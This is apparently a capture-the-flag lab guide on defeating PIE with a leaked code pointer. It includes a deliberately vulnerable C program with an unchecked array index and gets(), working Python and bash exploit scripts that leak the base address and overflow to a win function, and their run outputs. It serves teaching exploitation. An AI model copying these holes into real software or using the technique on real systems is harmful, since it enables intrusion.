# Defeating PIE with a leak

> **Category:** PWN · Mitigations · **Difficulty:** Intermediate · **Owner:** P3 · **Lab demo:** `solves/s13_pie_leak.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [Partial overwrite (PIE without a leak)](../partial-overwrite/README.md) · [ret2win (stack overflow to a win function)](../ret2win/README.md) · [Stack canary bypass](../stack-canary-bypass/README.md)
> **Practice first:** exercise P13 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** PIE randomises the binary's base address, but every function keeps its offset. One leaked code address gives the base and therefore every address.
- **Objective:** Leak a code pointer, compute the base, then exploit as if PIE were off.
- **Concepts:** Base + offset, page alignment (low 12 bits fixed), out-of-bounds reads.
- **Typical difficulty:** Intermediate.

## Recognition

- `checksec`: PIE enabled; addresses in `nm` look like `0x13ab`.
- Any print of an array index, format string, uninitialised variable or `%p` output.
- Leaked values starting with `0x55`/`0x56` (PIE code) on Linux.

## Prerequisites

- base = leak − offset_of_leaked_address (from `objdump`/`nm`); base ends in `000`.
- Saved return address points just after the `call` in the caller.

## Tools

| Tool | When / why | Key command |
|---|---|---|
| pwntools | Drive the menu, pack addresses | `io.sendlineafter(b'> ', b'1')` |
| objdump / nm | Offsets of the call site and win | `objdump -d chall \| grep -A1 'call.*<vuln>'` |
| gdb + pwndbg/GEF | See registers/stack at the crash, check offsets | `gdb ./chall` → `cyclic 200` → `r` → `cyclic -l $rsp` |
| ROPgadget / ropper | List gadgets | `ROPgadget --binary ./chall \| grep 'pop rdi'` |

### Scripts and automation

- `challenges/pwn/scripts/pwn_triage.py ./chall` (protections, dangerous calls, win symbols, gadgets, suggested technique)
- `challenges/pwn/scripts/find_offset.py ./chall` (static) or `--cyclic` (crash + core file)

## Solving workflow

1. Find the leak primitive and leak a code pointer.
2. Identify what it points to (return site, function) and subtract its offset.
3. Check base ends in 000.
4. Rebuild the exploit with `elf.address = base`.

**If that fails:**
- No leak → [partial overwrite](../partial-overwrite/README.md) of the low bytes.
- Leak only libc/stack → work from libc instead (ret2libc with libc base).

## Worked example (verified in the local lab)

`vuln()` prints `items[idx]` without a bounds check, then reads a comment with `gets()`.

Challenge files (`public/13/`): `13_pie_leak.c`, `chall`, `common.h`, `flag.txt`

<!-- BEGIN lab-source src/13_pie_leak.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/13_pie_leak.c`_

```c
#define WITH_FLAG_FUNCTION
#include "common.h"
/* PIE: code addresses are random, but the low 12 bits and the distances between functions are fixed.
   'show' reads items[idx] without a bounds check, so it leaks the saved return address (into main). */
void win(void) { print_flag(); }
void vuln(void) {
    long items[4] = {11, 22, 33, 44};
    char buf[32];
    int idx = 0;
    printf("Which item? ");
    if (scanf("%d%*c", &idx) != 1) return;
    printf("item %d = %#lx\n", idx, items[idx]);                                   /* BUG: no bounds check */
    printf("Comment: ");
    gets(buf);                                                                      /* BUG */
}
int main(void) { setup(); vuln(); puts("bye"); return 0; }
```
<!-- END lab-source src/13_pie_leak.c -->

<!-- BEGIN demo-code s13 -->
_File: `challenges/pwn/scripts/lab/solves/s13_pie_leak.py`_

```python
"""13 PIE leak: items[5] is the saved return address (into main). Subtract its known offset to get the PIE
base, then overflow with ret + win at their real addresses."""
import re
import subprocess
from common import chall, start, step, show, done, find_flag, protections
from pwn import p64, ROP

elf, path, _ = chall("13")
show("protections", protections(elf))
asm = subprocess.run(["objdump", "-d", "--no-show-raw-insn", path], capture_output=True, text=True).stdout
ret_site = int(re.search(r"call +\w+ <vuln>\n +([0-9a-f]+):", asm).group(1), 16)
show("return site in main (offset)", hex(ret_site))
step("items[] is at rbp-0x20, the return address at rbp+8: index (0x20 + 8) / 8 = 5")
_, io = start("13")
io.sendlineafter(b"item? ", b"5")
leak = int(io.recvline().split(b"= ")[1], 16)
elf.address = leak - ret_site
show("leaked", hex(leak))
show("PIE base", hex(elf.address))
ret = ROP(elf).find_gadget(["ret"])[0]
step("buf at rbp-0x40: 0x48 bytes to the return address; ret keeps the stack 16-byte aligned for printf")
io.sendlineafter(b"Comment: ", b"A" * 0x48 + p64(ret) + p64(elf.symbols["win"]))
out = io.recvall(timeout=3)
show("output", out)
done(find_flag(out))
```
<!-- END demo-code s13 -->

Output of the verified run:

<!-- BEGIN demo-output s13 -->
```text
$ python3 solves/s13_pie_leak.py
protections: arch=amd64 RELRO=Full canary=False NX=True PIE=True
    return site in main (offset): 0x1471
[*] items[] is at rbp-0x20, the return address at rbp+8: index (0x20 + 8) / 8 = 5
    leaked: 0x5565bfadf471
    PIE base: 0x5565bfade000
[*] buf at rbp-0x40: 0x48 bytes to the return address; ret keeps the stack 16-byte aligned for printf
    output: b'FLAG{one_leak_defeats_pie}\n\n'
[+] FLAG: FLAG{one_leak_defeats_pie}
```
<!-- END demo-output s13 -->

**Why it works:** items[] is at rbp-0x20, so index 5 is rbp+8: the saved return address into main, whose offset is known.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s13 -->
_File: `challenges/pwn/scripts/lab/solves/s13_pie_leak.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 13 PIE leak from a Kali terminal: item 5 is the saved return address; objdump gives its offset in main,
# so base = leak - offset. Then gets() overflow with ret + win (ROPgadget/nm offsets + base).
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=13; cd ../public/$N
p64() { perl -e 'print pack("Q<", hex($ARGV[0]))' "$1"; }       # 8-byte little-endian
site=$(objdump -d chall | grep -A1 'call.*<vuln>' | tail -1 | awk '{print $1}' | tr -d ':')
win=$(nm chall | awk '$3=="win"{print $1}')
ret=$(ROPgadget --binary chall --only ret | awk '/: ret$/ && !f {print $1; f=1}')
coproc P { ./chall; }
exec {IN}<&"${P[0]}" {OUT}>&"${P[1]}"
echo 5 >&$OUT; read -t 5 -r line <&$IN; echo "[*] $line"
leak=${line##*= }; base=$(( leak - 0x$site ))
printf '[*] return site 0x%s -> PIE base 0x%x\n' "$site" $base
{ printf 'A%.0s' {1..72}; p64 $(printf %x $(( base + ret ))); p64 $(printf %x $(( base + 0x$win ))); echo; } >&$OUT
timeout 3 cat <&$IN | tee /tmp/o$N || true
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
```
<!-- END demo-kali s13 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s13 -->
```text
$ bash solves/s13_pie_leak.sh
[*] Which item? item 5 = 0x5568f827f471
[*] return site 0x1471 -> PIE base 0x5568f827e000
Comment: FLAG{one_leak_defeats_pie}

[+] FLAG: FLAG{one_leak_defeats_pie}

[stderr]
s13_pie_leak.sh: line 10:  2466 Segmentation fault      ./chall
```
<!-- END demo-kali-output s13 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Subtracting the function start instead of the return site.
- Forgetting the alignment `ret` before win.

### Advanced techniques and variations

- Leak via format string `%N$p` (see [format string](../format-string/README.md)).
- Same arithmetic for libc base and stack addresses.

## Quick reference

| Clue / situation | First action |
|---|---|
| PIE + any leak | base = leak − offset |
| Leak ends in the same 3 hex digits each run | It's a code pointer |
